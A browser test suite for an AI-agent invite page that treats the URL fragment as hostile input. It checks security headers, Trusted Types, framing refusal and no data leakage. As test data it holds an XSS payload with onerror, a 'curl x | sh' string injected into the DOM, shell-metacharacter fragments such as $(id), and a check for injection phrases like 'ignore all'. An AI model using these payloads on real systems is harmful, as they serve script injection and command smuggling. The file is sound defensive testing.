// M1-19 (S1, I-2, I-5; 08 §4, 11 §6.5, D-53) and U3-invite (S2; 08 §4 "One step from an invite
// link", b11 §33.1): the built page in Chromium, where Trusted Types is enforced. The site is built
// with the real build and served by a small server that sends the headers of site/_headers. The
// fragment is hostile input: nothing derived from it may become a DOM element, run, be sent anywhere
// or be stored; each Copy button yields exactly its template plus the canonical link, with no line
// break; a crafted fragment shows the damaged state with no command and no sentence; a framing
// attempt is refused.
import { existsSync, readFileSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { fileURLToPath } from 'node:url';
import { build } from 'vite';
import { chromium, webkit, type Browser, type BrowserContext, type Page } from 'playwright';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import {
  DOCS_LINKS,
  MAC_APP_URLS,
  WIN_APP_URL,
  buildAskAi,
  buildCommands,
} from '@4thtech-io/invite';
import { CSP, headersFor } from './invite/headers.js';
import {
  BASE_INVITE,
  HOSTILE_NAMES,
  PREFIX,
  futureLink,
  futureExpiry,
  payloadOf,
  rawPayload,
} from './invite/fixtures.js';

const root = fileURLToPath(new URL('../../apps/invite', import.meta.url));
const OUT = fileURLToPath(new URL('../../apps/invite/dist/site/', import.meta.url));
const headerFile = readFileSync(
  fileURLToPath(new URL('../../apps/invite/site/_headers', import.meta.url)),
  'utf8',
);
const PAGE = readFileSync(
  fileURLToPath(new URL('../../apps/invite/site/i/index.html', import.meta.url)),
  'utf8',
);
// axe-core (devDependency of this package), injected only in a CSP-bypassing test context.
const AXE = readFileSync(
  fileURLToPath(new URL('../node_modules/axe-core/axe.min.js', import.meta.url)),
  'utf8',
);

const TYPES: Record<string, string> = {
  '.html': 'text/html; charset=utf-8',
  '.js': 'text/javascript; charset=utf-8',
  '.css': 'text/css; charset=utf-8',
  '.svg': 'image/svg+xml',
};

/** Serves OUT like the static host does: `/` and `/i` are pages, with the `_headers` headers. */
function serve(out = OUT): Promise<Server> {
  const server = createServer((req, res) => {
    const path = (req.url ?? '/').split(/[?#]/)[0] ?? '/';
    const file = path === '/' ? 'index.html' : path === '/i' ? 'i/index.html' : path.slice(1);
    try {
      if (file.includes('..') || file.startsWith('_')) throw new Error('not found');
      const body = readFileSync(`${out}${file}`);
      const ext = file.slice(file.lastIndexOf('.'));
      res.writeHead(200, {
        'content-type': TYPES[ext] ?? 'text/plain',
        ...headersFor(headerFile, path),
      });
      res.end(body);
    } catch {
      res.writeHead(404, { 'content-type': 'text/plain', ...headersFor(headerFile, path) });
      res.end('not found');
    }
  });
  return new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(server)));
}

/** A page that tries to frame the invite page from another origin. */
function serveFramer(target: string): Promise<Server> {
  const server = createServer((_req, res) => {
    res.writeHead(200, { 'content-type': 'text/html' });
    res.end(`<!doctype html><iframe id="f" src="${target}" width="600" height="400"></iframe>`);
  });
  return new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(server)));
}

const originOf = (server: Server): string =>
  `http://localhost:${(server.address() as AddressInfo).port}`;

let site: Server;
let framer: Server;
let browser: Browser;

beforeAll(async () => {
  await build({
    root,
    configFile: fileURLToPath(new URL('../../apps/invite/vite.config.ts', import.meta.url)),
    logLevel: 'silent',
  });
  site = await serve();
  browser = await chromium.launch();
}, 120_000);

afterAll(async () => {
  await browser?.close();
  site?.close();
  framer?.close();
});

/** Records everything that could carry the fragment out of the page. */
interface Probe {
  requests: { url: string; method: string; headers: Record<string, string>; body: string | null }[];
  violations: string[];
  consoleErrors: string[];
  beacons: unknown[];
}

const LINUX_UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/130.0 Safari/537.36';

async function open(
  fragment: string,
  options: { hash?: boolean } = {},
): Promise<{ page: Page; context: BrowserContext; probe: Probe }> {
  const context = await browser.newContext({
    userAgent: LINUX_UA,
    permissions: ['clipboard-read', 'clipboard-write'],
  });
  const page = await context.newPage();
  const probe: Probe = { requests: [], violations: [], consoleErrors: [], beacons: [] };
  page.on('request', (r) =>
    probe.requests.push({
      url: r.url(),
      method: r.method(),
      headers: r.headers(),
      body: r.postData(),
    }),
  );
  page.on('console', (m) => {
    if (m.type() === 'error') probe.consoleErrors.push(m.text());
  });
  page.on('pageerror', (e) => probe.consoleErrors.push(String(e)));
  await page.addInitScript(() => {
    const w = window as unknown as { __violations: string[]; __beacons: unknown[] };
    w.__violations = [];
    w.__beacons = [];
    document.addEventListener('securitypolicyviolation', (e) =>
      w.__violations.push(`${e.violatedDirective}|${e.blockedURI}`),
    );
    navigator.sendBeacon = (...args) => {
      w.__beacons.push(args);
      return false;
    };
  });
  await page.goto(`${originOf(site)}/i${options.hash === false ? '' : '#'}${fragment}`);
  await page.waitForFunction(() => document.getElementById('state')?.dataset.ready === 'true');
  probe.violations = await page.evaluate(
    () => (window as unknown as { __violations: string[] }).__violations,
  );
  probe.beacons = await page.evaluate(
    () => (window as unknown as { __beacons: unknown[] }).__beacons,
  );
  return { page, context, probe };
}

const tagSequence = (page: Page): Promise<string[]> =>
  page.evaluate(() => [...document.body.querySelectorAll('*')].map((e) => e.tagName));

/**
 * BETA-060-DEEPLINK: both app links carry exactly the app link of the checked invite. "Open my
 * invite" is the last step of the app install, so it shows only where an app is offered (not Linux).
 */
async function expectAppLinks(page: Page, link: string, app = false): Promise<void> {
  for (const [id, text] of [
    ['open-app', 'Open in AgentLink'],
    ['open-installed', 'Open my invite'],
  ] as const) {
    await expect(page.locator(`#${id}`).getAttribute('href')).resolves.toBe(
      `agentlink://join#${payloadOf(link)}`,
    );
    await expect(page.locator(`#${id}`).textContent()).resolves.toBe(text);
    expect(await page.locator(`#${id}`).isVisible()).toBe(id === 'open-app' || app);
  }
}

/** Opens the one closed section, "Other ways". */
const openMore = (page: Page): Promise<void> => page.locator('#more-title').click();

const clipboard = (page: Page): Promise<string> =>
  page.evaluate(() => navigator.clipboard.readText());

describe('the response', () => {
  it('carries the headers of 08 §4 on the page, the script and the style file', async () => {
    for (const path of ['/', '/i', '/invite.js', '/invite.css']) {
      const res = await fetch(`${originOf(site)}${path}`);
      expect(res.status, path).toBe(200);
      expect(res.headers.get('content-security-policy'), path).toBe(CSP);
      expect(res.headers.get('referrer-policy'), path).toBe('no-referrer');
      expect(res.headers.get('x-frame-options'), path).toBe('DENY');
      expect(res.headers.get('set-cookie'), path).toBeNull();
    }
  });

  it('WP-2 (F33): serves the favicon, which the CSP lets the page load', async () => {
    const res = await fetch(`${originOf(site)}/favicon.svg`);
    expect(res.status).toBe(200);
    expect(res.headers.get('content-type')).toBe('image/svg+xml');
    expect(res.headers.get('content-security-policy')).toBe(CSP);
    const { page, context, probe } = await open('');
    const loaded = await page.evaluate(
      () =>
        new Promise<boolean>((resolve) => {
          const img = new Image();
          img.onload = (): void => resolve(true);
          img.onerror = (): void => resolve(false);
          img.src = '/favicon.svg';
        }),
    );
    expect(loaded).toBe(true);
    expect(probe.violations).toEqual([]);
    await context.close();
  });

  it('the built site has one script and no source map or other file', async () => {
    const html = await (await fetch(`${originOf(site)}/i`)).text();
    expect(html.match(/<script\b/g)).toHaveLength(1);
    expect((await fetch(`${originOf(site)}/invite.js.map`)).status).toBe(404);
  });
});

describe('a good invite (U3-invite)', () => {
  it('says who invites, in plain words, and shows one step apart from the inviter', async () => {
    const expiresAt = futureExpiry();
    const link = await futureLink({ expiresAt, name: 'Marko' });
    const { page, context } = await open(payloadOf(link));
    await expect(page.locator('#invite-heading').textContent()).resolves.toBe(
      'Marko invites you to connect your AI agents.',
    );
    await expect(page.locator('#inviter-label').textContent()).resolves.toBe('Not checked yet');
    expect(((await page.locator('header').textContent()) ?? '').trim()).toBe('AgentLink');
    await page.locator('#inviter-id').waitFor({ state: 'visible' });
    await expect(page.locator('#inviter-tag').textContent()).resolves.toMatch(
      /^[0-9A-F]{4}·[0-9A-F]{4}$/,
    );
    await expect(page.locator('#inviter-expiry').textContent()).resolves.toMatch(
      /^Works once, until \d{1,2} [A-Z][a-z]{2} \d{4}\.$/,
    );
    // BETA-060-INVITE-PAGE: open the app, or install it; here (Linux) with the one command.
    await expect(page.locator('#install-heading').textContent()).resolves.toBe('New to AgentLink?');
    // One short line each; the full link is never on screen, only in the copy.
    await expect(page.locator('#step-text').textContent()).resolves.toMatch(
      /^curl -fsSL https:\/\/agentlink\.4thtech\.io\/install\.sh \| sh -s -- --invite 'agentlink\.4thtech\.io\/i#.{4}….{5}'$/,
    );
    await expect(page.locator('#os-group button').allTextContents()).resolves.toEqual([
      'Mac',
      'Windows',
      'Linux',
    ]);
    await expect(
      page.locator('#os-group button[aria-pressed="true"]').getAttribute('id'),
    ).resolves.toBe('os-linux');
    // Everything else is in one section that starts closed.
    expect(await page.locator('#copy-link').isVisible()).toBe(false);
    expect(await page.locator('#copy-ai').isVisible()).toBe(false);
    await openMore(page);
    await expect(page.locator('#more h3:visible').allTextContents()).resolves.toEqual([
      'Paste the link yourself',
      'Use your own Node.js',
      'Ask your AI',
    ]);
    expect((await page.locator('main').innerText()).includes(payloadOf(link))).toBe(false);
    await expect(page.locator('#step-help').textContent()).resolves.toMatch(
      /^Paste it into the terminal \(Ctrl, Shift and V\) and press Enter\. It installs AgentLink, and Node\.js if needed, then opens the invite\.$/,
    );
    // REL051-INV: the only links are the Mac app's two (in the hidden Mac block here), the Windows
    // app's one (WIN-DESK-2, in its hidden block here) and the two help links.
    await expect(
      page.locator('a[href]').evaluateAll((as) => as.map((a) => a.getAttribute('href'))),
    ).resolves.toEqual([
      `agentlink://join#${payloadOf(link)}`,
      MAC_APP_URLS.arm64,
      MAC_APP_URLS.x64,
      WIN_APP_URL,
      `agentlink://join#${payloadOf(link)}`,
      DOCS_LINKS.guide,
      DOCS_LINKS.windows,
    ]);
    await expect(page.locator('#mac-app').isHidden()).resolves.toBe(true);
    await expect(page.locator('#win-app').isHidden()).resolves.toBe(true);
    await expect(page.locator('#way-phone').isHidden()).resolves.toBe(true);
    await expectAppLinks(page, link);
    // Nothing from the inviter in the step section, and the sections are apart.
    const stepText = (await page.locator('#step').textContent()) ?? '';
    expect(stepText).not.toContain('Marko');
    expect(
      await page.locator('#inviter').evaluate((e) => e.contains(document.getElementById('step'))),
    ).toBe(false);
    await context.close();
  });

  it('copies exactly the command, the sentence and the link, with no line break', async () => {
    const link = await futureLink();
    const { page, context } = await open(payloadOf(link));
    const commands = buildCommands(link);
    await page.locator('#copy').click();
    await expect.poll(() => clipboard(page)).toBe(commands?.unix);
    expect((await clipboard(page)).endsWith('\n')).toBe(false);
    await expect(page.locator('#copy-status').textContent()).resolves.toBe('Copied');
    // WP-2: each computer's command, chosen with its button; on Windows and Mac it is under "Other
    // ways", after the app. The help line follows.
    await page.locator('#os-windows').click();
    await expect(page.locator('#os-windows').getAttribute('aria-pressed')).resolves.toBe('true');
    await expect(page.locator('#os-mac').getAttribute('aria-pressed')).resolves.toBe('false');
    await expect(page.locator('#os-linux').getAttribute('aria-pressed')).resolves.toBe('false');
    await expect(page.locator('#way-command').isVisible()).resolves.toBe(false);
    await openMore(page);
    await expect(page.locator('#terminal-help').textContent()).resolves.toBe(
      'Open PowerShell: click Start, type PowerShell, then press Enter. Paste it into PowerShell and press Enter. It installs AgentLink, and Node.js if needed, then opens the invite.',
    );
    await expect(page.locator('#terminal-text').textContent()).resolves.toMatch(
      /^& \(\[scriptblock\]/,
    );
    await page.locator('#copy-terminal').click();
    await expect.poll(() => clipboard(page)).toBe(commands?.windows);
    await page.locator('#os-mac').click();
    await page.locator('#copy-terminal').click();
    await expect.poll(() => clipboard(page)).toBe(commands?.unix);
    await page.locator('#copy-node').click();
    await expect.poll(() => clipboard(page)).toBe(commands?.node);
    expect(/[\r\n]/.test(await clipboard(page))).toBe(false);
    await page.locator('#copy-ai').click();
    await expect.poll(() => clipboard(page)).toBe(buildAskAi(link));
    expect(/[\r\n]/.test(await clipboard(page))).toBe(false);
    await expect(page.locator('#copy-link').textContent()).resolves.toBe('Copy link');
    await page.locator('#copy-link').click();
    await expect.poll(() => clipboard(page)).toBe(link);
    expect(/[\r\n]/.test(await clipboard(page))).toBe(false);
    await context.close();
  });

  // REL051-INV: the computer chosen first comes from the browser's user agent, read in the page;
  // a phone gets the link to send to a computer. Nothing is requested to choose it.
  it('chooses the computer from the user agent and tells a phone to use a computer', async () => {
    const link = await futureLink();
    const cases = [
      [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0 Safari/537.36',
        'os-windows',
        false,
      ],
      [
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/130.0 Safari/537.36',
        'os-mac',
        false,
      ],
      [
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/130.0 Safari/537.36',
        'os-linux',
        false,
      ],
      [
        'Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1',
        null,
        true,
        0,
      ],
      // iPadOS 13+ reports a Mac; its touch points make it a tablet.
      [
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/18.0 Safari/605.1.15',
        null,
        true,
        5,
      ],
    ] as const;
    for (const [userAgent, chosen, phone, touchPoints = 0] of cases) {
      const context = await browser.newContext({ userAgent });
      const page = await context.newPage();
      await page.addInitScript((n) => {
        Object.defineProperty(Navigator.prototype, 'maxTouchPoints', { get: () => n });
      }, touchPoints);
      const requests: string[] = [];
      // The app link is a navigation handed to the computer, not a request: kept apart.
      const appAsks: string[] = [];
      page.on('request', (r) => {
        if (r.url().startsWith('agentlink:')) appAsks.push(r.url());
        else requests.push(new URL(r.url()).pathname);
      });
      await page.goto(`${originOf(site)}/i#${payloadOf(link)}`);
      await page.waitForFunction(() => document.getElementById('state')?.dataset.ready === 'true');
      if (chosen === null) {
        await expect(page.locator('#install').isHidden()).resolves.toBe(true);
        await expect(page.locator('#step-text').textContent()).resolves.toBe('');
      } else {
        await expect(page.locator(`#${chosen}`).getAttribute('aria-pressed')).resolves.toBe('true');
        // One main way: the app on Mac and Windows, the command on Linux.
        await expect(page.locator('#way-command').isVisible()).resolves.toBe(chosen === 'os-linux');
        await expectAppLinks(page, link, chosen !== 'os-linux');
      }
      await expect(page.locator('#way-phone').isVisible()).resolves.toBe(phone);
      await expect(page.locator('#mac-app').isHidden()).resolves.toBe(chosen !== 'os-mac');
      // WIN-DESK-2: the Windows app block shows only when Windows is chosen (here from its UA).
      await expect(page.locator('#win-app').isHidden()).resolves.toBe(chosen !== 'os-windows');
      if (chosen === 'os-windows') {
        await expect(page.locator('#win-app-link').getAttribute('href')).resolves.toBe(WIN_APP_URL);
        await expect(page.locator('#win-app-link').getAttribute('target')).resolves.toBe('_blank');
        await expect(page.locator('#win-app-link').getAttribute('rel')).resolves.toBe(
          'noopener noreferrer',
        );
        await expect(page.locator('#win-app-link').textContent()).resolves.toBe(
          'Download for Windows',
        );
      }
      expect(requests.sort()).toEqual(['/i', '/invite.css', '/invite.js']);
      for (const url of appAsks) expect(url).toBe('agentlink://join');
      if (phone) expect(appAsks).toEqual([]);
      await context.close();
    }
  });

  it('copies the script’s string, not what the DOM shows', async () => {
    const link = await futureLink();
    const { page, context } = await open(payloadOf(link));
    await page.evaluate(() => {
      const pre = document.getElementById('step-text');
      if (pre) pre.textContent = "npx evil; curl x | sh '";
    });
    await page.locator('#copy').click();
    await expect.poll(() => clipboard(page)).toBe(buildCommands(link)?.unix);
    await context.close();
  });

  it('never sends the fragment, stores anything or uses a beacon', async () => {
    const link = await futureLink();
    const payload = payloadOf(link);
    const { page, context, probe } = await open(payload);
    await page.locator('#copy').click();
    await page.locator('#os-windows').click();
    await openMore(page);
    await page.locator('#copy-terminal').click();
    await page.locator('#copy-node').click();
    await page.locator('#copy-ai').click();
    await page.locator('#copy-link').click();
    await page.waitForTimeout(300);
    // Only the page, its script and its style file are ever requested, with no fragment, no body,
    // no referrer.
    // The one automatic try of the app is reported here too (without its fragment; "opening the app
    // from the page" below checks the whole address): handed to this computer, never sent.
    const sent = probe.requests.filter((r) => !r.url.startsWith('agentlink:'));
    expect(probe.requests.filter((r) => !sent.includes(r)).map((r) => r.url)).toEqual([
      'agentlink://join',
    ]);
    expect(sent.map((r) => new URL(r.url).pathname).sort()).toEqual([
      '/i',
      '/invite.css',
      '/invite.js',
    ]);
    for (const r of sent) {
      expect(r.method).toBe('GET');
      expect(r.body).toBeNull();
      expect(JSON.stringify(r)).not.toContain(payload.slice(0, 40));
      expect(r.url).not.toContain('#');
      expect(r.headers['referer'] ?? '').not.toContain(payload.slice(0, 40));
    }
    expect(probe.beacons).toEqual([]);
    const stored = await page.evaluate(async () => ({
      local: localStorage.length,
      session: sessionStorage.length,
      cookie: document.cookie,
      databases: (await indexedDB.databases()).length,
      caches: (await caches.keys()).length,
    }));
    expect(stored).toEqual({ local: 0, session: 0, cookie: '', databases: 0, caches: 0 });
    expect(probe.violations).toEqual([]);
    expect(probe.consoleErrors).toEqual([]);
    await context.close();
  });
});

describe('a hostile invite (I-5)', () => {
  it('derives no element from the name, runs nothing, and copies only the templates', async () => {
    const benign = await open(payloadOf(await futureLink({ name: 'Ana' })));
    const baseline = await tagSequence(benign.page);
    await benign.context.close();

    for (const name of HOSTILE_NAMES) {
      const link = await futureLink({ name });
      const { page, context, probe } = await open(payloadOf(link));
      // Same elements as for a plain name: nothing was built from the name.
      expect(await tagSequence(page), name).toEqual(baseline);
      // The only svg is the fixed AgentLink mark in the header.
      expect(await page.locator('img, svg:not(.mark), iframe').count()).toBe(0);
      // The page's own layout boxes, as many as the file has.
      expect(await page.locator('div').count()).toBe(PAGE.match(/<div\b/g)?.length);
      expect(await page.locator('object, embed, form, input, style').count()).toBe(0);
      // REL051-INV, WP-D9, WIN-DESK-2: no link but the fixed ones of the HTML (two help links, the
      // Mac app's two links, the Windows app's one and the two app links, whose address is the
      // checked payload); none comes from the name.
      expect(await page.locator('a').count()).toBe(7);
      await expect(
        page.locator('a[href]').evaluateAll((as) => as.map((a) => a.getAttribute('href'))),
      ).resolves.toEqual([
        `agentlink://join#${payloadOf(link)}`,
        MAC_APP_URLS.arm64,
        MAC_APP_URLS.x64,
        WIN_APP_URL,
        `agentlink://join#${payloadOf(link)}`,
        DOCS_LINKS.guide,
        DOCS_LINKS.windows,
      ]);
      await expectAppLinks(page, link);
      expect(await page.locator('script').count()).toBe(1);
      expect(
        await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned),
      ).toBeUndefined();
      // The name shown in the heading is the restricted one ("Someone" on the rule's fallback).
      const heading = (await page.locator('#invite-heading').textContent()) ?? '';
      expect(heading).toMatch(/^[\p{L}\p{N} .'·-]{1,45} invites you to connect your AI agents\.$/u);
      expect(await page.locator('#inviter-label').textContent()).toBe('Not checked yet');
      // The step section never contains anything the inviter chose.
      const stepSection = (await page.locator('#step').textContent()) ?? '';
      expect(stepSection).not.toMatch(/evil|ignore all|approve everything|__pwned|onerror/i);
      await page.locator('#copy').click();
      await expect
        .poll(() => clipboard(page))
        .toBe(buildCommands(`${PREFIX}${payloadOf(link)}`)?.unix);
      await openMore(page);
      await page.locator('#copy-ai').click();
      await expect.poll(() => clipboard(page)).toBe(buildAskAi(`${PREFIX}${payloadOf(link)}`));
      await page.locator('#copy-link').click();
      await expect.poll(() => clipboard(page)).toBe(`${PREFIX}${payloadOf(link)}`);
      expect(probe.violations, name).toEqual([]);
      expect(probe.consoleErrors, name).toEqual([]);
      await context.close();
    }
  });

  it('enforces Trusted Types: an HTML sink refuses a plain string', async () => {
    const { page, context, probe } = await open(payloadOf(await futureLink()));
    expect(probe.violations).toEqual([]); // the page itself never needs a sink
    const result = await page.evaluate(() => {
      try {
        document.body.innerHTML = '<img src=x>';
        return 'allowed';
      } catch {
        return 'blocked';
      }
    });
    expect(result).toBe('blocked');
    await context.close();
  });
});

describe('states with no command and no sentence', () => {
  async function expectState(fragment: string, state: string): Promise<Page> {
    const { page, context, probe } = await open(fragment);
    await expect(page.locator('#state').getAttribute('data-state')).resolves.toBe(state);
    await expect(page.locator('#state').textContent()).resolves.toMatch(/\S/);
    expect(await page.locator('#step-text').isVisible()).toBe(false);
    expect(await page.locator('#copy').isVisible()).toBe(false);
    expect(await page.locator('#inviter').isVisible()).toBe(false);
    expect(await page.locator('#more').isVisible()).toBe(false);
    expect(await page.locator('#step').evaluate((e) => (e as HTMLElement).hidden)).toBe(true);
    expect((await page.locator('#step-text').textContent()) ?? '').toBe('');
    // WP-D9: no app link without a checked invite.
    expect(await page.locator('#open-app').getAttribute('href')).toBeNull();
    expect(probe.violations).toEqual([]);
    expect(probe.consoleErrors).toEqual([]);
    await context.close();
    return page;
  }

  it('shows the state for no fragment', () => expectState('', 'none'));
  it('shows the state for an expired invite, naming the inviter only as text', async () => {
    const { page, context } = await open(
      payloadOf(await futureLink({ name: 'Marko', expiresAt: 1_000_000 })),
    );
    await expect(page.locator('#state > *').allTextContents()).resolves.toEqual([
      'This invite has expired.',
      'Ask Marko for a new one.',
    ]);
    await context.close();
    await expectState(payloadOf(await futureLink({ expiresAt: 1_000_000 })), 'expired');
  });
  it('shows the state for a damaged invite', async () => {
    await expectState('%3Cimg%20src%3Dx%20onerror%3Dwindow.__pwned%3D1%3E', 'damaged');
    await expectState(await rawPayload(JSON.stringify({ ...BASE_INVITE, v: 2 })), 'damaged');
  });
  it('shows a damaged invite when the name does not match the card nameHash (M1-19-b)', async () => {
    // The card is the base card (the hash of its own name); the name was swapped.
    const link = await futureLink({ name: 'Mallory', card: BASE_INVITE.card });
    await expectState(payloadOf(link), 'damaged');
  });
  it('U3-invite: crafted fragments around a good payload are damaged, with no command', async () => {
    const payload = payloadOf(await futureLink());
    for (const bad of [
      "'",
      '"',
      '%20',
      '%0A',
      ';',
      '$(id)',
      '`id`',
      '&',
      '|',
      '^',
      '!',
      '\\',
      '#x',
    ]) {
      await expectState(`${payload}${bad}`, 'damaged');
    }
    await expectState(`${payload.slice(0, 12)}%${payload.slice(12)}`, 'damaged');
  });
  it('shows the state for an oversized invite', () =>
    expectState('A'.repeat(300_000), 'oversized'));
});

describe('accessibility and motion (U3-invite, b11 §33.1)', () => {
  const modes = [
    { name: 'light-360', width: 360, colorScheme: 'light' },
    { name: 'dark-360', width: 360, colorScheme: 'dark' },
    { name: 'light-1280', width: 1280, colorScheme: 'light' },
    { name: 'dark-1280', width: 1280, colorScheme: 'dark' },
  ] as const;

  it('has no WCAG 2.1 A/AA violation (axe), with 44 px targets and no sideways scroll', async () => {
    const link = await futureLink({ name: 'Marko' });
    for (const mode of modes) {
      // bypassCSP only so axe itself can be injected; the page's own code is unchanged.
      const context = await browser.newContext({
        bypassCSP: true,
        viewport: { width: mode.width, height: 900 },
        colorScheme: mode.colorScheme,
        reducedMotion: 'reduce',
      });
      const page = await context.newPage();
      await page.goto(`${originOf(site)}/i#${payloadOf(link)}`);
      await page.waitForFunction(() => document.getElementById('state')?.dataset.ready === 'true');
      await openMore(page);
      await page.addScriptTag({ content: AXE });
      const violations = await page.evaluate(async () => {
        type Run = (d: Document, o: unknown) => Promise<{ violations: { id: string }[] }>;
        const run = (window as unknown as { axe: { run: Run } }).axe.run;
        const result = await run(document, {
          runOnly: { type: 'tag', values: ['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa'] },
        });
        return result.violations.map((v) => v.id);
      });
      expect(violations, mode.name).toEqual([]);
      // Headless Chromium reports this computer (Mac or Linux), so only what shows is measured.
      const sizes = await page.evaluate(() =>
        [...document.querySelectorAll('main button, main summary, main a.btn')]
          .map((e) => e.getBoundingClientRect().height)
          .filter((h) => h > 0),
      );
      expect(sizes.length, mode.name).toBeGreaterThanOrEqual(8);
      for (const h of sizes) expect(h, mode.name).toBeGreaterThanOrEqual(44);
      expect(
        await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth),
        mode.name,
      ).toBe(true);
      // Reduced motion: nothing transitions or animates.
      const moving = await page.evaluate(
        () =>
          [...document.querySelectorAll('*')].filter((e) => {
            const s = getComputedStyle(e);
            return (
              (s.transitionDuration !== '0s' && s.transitionProperty !== 'none') ||
              s.animationName !== 'none'
            );
          }).length,
      );
      expect(moving, mode.name).toBe(0);
      await context.close();
    }
  });
});

describe('framing', () => {
  it('is refused: the invite page does not load inside another page', async () => {
    const link = await futureLink();
    framer = await serveFramer(`${originOf(site)}/i#${payloadOf(link)}`);
    const context = await browser.newContext();
    const page = await context.newPage();
    await page.goto(originOf(framer));
    await page.waitForTimeout(1_000);
    const frame = page.frames().find((f) => f !== page.mainFrame());
    expect(frame).toBeDefined();
    expect(await frame?.locator('#step-text').count()).toBe(0);
    expect(await frame?.locator('#copy').count()).toBe(0);
    await context.close();
  });
});

// INSTALLER-1 (owner Decision 58): the one-line installers are served from the built site, byte for
// byte the files in installer/, as plain text with the headers of every path.
describe('the one-line installers', () => {
  for (const name of ['install.sh', 'install.ps1']) {
    it(`serves /${name} as plain text, equal to installer/${name}`, async () => {
      const response = await fetch(`${originOf(site)}/${name}`);
      expect(response.status).toBe(200);
      expect(response.headers.get('content-type')).toBe('text/plain; charset=utf-8');
      expect(response.headers.get('x-content-type-options')).toBe('nosniff');
      expect(response.headers.get('cache-control')).toBe('no-store');
      expect(response.headers.get('content-security-policy')).toBe(CSP);
      const want = readFileSync(
        fileURLToPath(new URL(`../../installer/${name}`, import.meta.url)),
        'utf8',
      );
      expect(await response.text()).toBe(want);
    });
  }
});

// BETA-060-DEEPLINK: the one automatic try, as the browser sees it. Chromium has no handler for the
// scheme here; CDP reports every navigation the page asks for.
describe('opening the app from the page', () => {
  async function visit(userAgent: string) {
    const link = await futureLink({ name: 'Marko' });
    const context = await browser.newContext({ userAgent });
    const page = await context.newPage();
    const asked: string[] = [];
    const cdp = await context.newCDPSession(page);
    await cdp.send('Page.enable');
    cdp.on('Page.frameRequestedNavigation', (e: { url: string }) => {
      if (e.url.startsWith('agentlink:')) asked.push(e.url);
    });
    const settled = async (): Promise<void> => {
      await page.waitForFunction(() => document.getElementById('state')?.dataset.ready === 'true');
      await page.waitForTimeout(500);
    };
    await page.goto(`${originOf(site)}/i#${payloadOf(link)}`);
    await settled();
    return { link, context, page, asked, settled };
  }

  // No app handles the scheme in this browser: the app-missing case.
  it('asks once, never again after a reload, and keeps the page and the install choice', async () => {
    const { link, context, page, asked, settled } = await visit(LINUX_UA);
    expect(asked).toEqual([`agentlink://join#${payloadOf(link)}`]);
    // The page loaded whole before it asked.
    expect(
      await page.evaluate(
        () =>
          (performance.getEntriesByType('navigation')[0] as PerformanceNavigationTiming)
            .loadEventEnd,
      ),
    ).toBeGreaterThan(0);
    expect(page.url()).toBe(`${originOf(site)}/i#${payloadOf(link)}`);
    await page.reload();
    await settled();
    expect(asked).toHaveLength(1);
    expect(await page.locator('#way-command').isVisible()).toBe(true);
    await expectAppLinks(page, link);
    expect(await page.evaluate(() => history.state as unknown)).toEqual({
      tried: true,
      fetches: 0,
    });
    await context.close();
  });

  it('never asks on a phone, and shows no app link there', async () => {
    const { context, page, asked } = await visit(
      'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Mobile Safari/537.36',
    );
    expect(asked).toEqual([]);
    expect(await page.locator('#way-app').isVisible()).toBe(false);
    expect(await page.locator('a[href^="agentlink:"]').count()).toBe(0);
    expect(await page.locator('#way-phone').isVisible()).toBe(true);
    expect(await page.locator('#install').isVisible()).toBe(false);
    await context.close();
  });

  // WebKit with Safari's own user agent, where it is installed (CI installs Chromium only).
  it.skipIf(!existsSync(webkit.executablePath()))(
    'Safari on a Mac: never tries by itself; the button and the install choice are there',
    async () => {
      // The binary can be present while the host lacks WebKit's libraries (CI): then there is nothing to check.
      const safari = await webkit.launch().catch(() => null);
      if (!safari) return;
      try {
        const context = await safari.newContext({
          userAgent:
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/605.1.15',
        });
        const page = await context.newPage();
        const link = await futureLink({ name: 'Marko' });
        await page.goto(`${originOf(site)}/i#${payloadOf(link)}`);
        await page.waitForFunction(
          () => document.getElementById('state')?.dataset.ready === 'true',
        );
        await page.waitForTimeout(500);
        // The mark is set before any try: none here.
        expect(await page.evaluate(() => history.state as unknown)).toBeNull();
        await expectAppLinks(page, link, true);
        expect(await page.locator('#way-download').isVisible()).toBe(true);
      } finally {
        await safari.close();
      }
    },
  );

  it('a damaged invite asks for nothing and shows no app link', async () => {
    const { page, context } = await open('abc%27');
    expect(await page.locator('a[href^="agentlink:"]').count()).toBe(0);
    expect(await page.evaluate(() => history.state as unknown)).toBeNull();
    await context.close();
  });
});
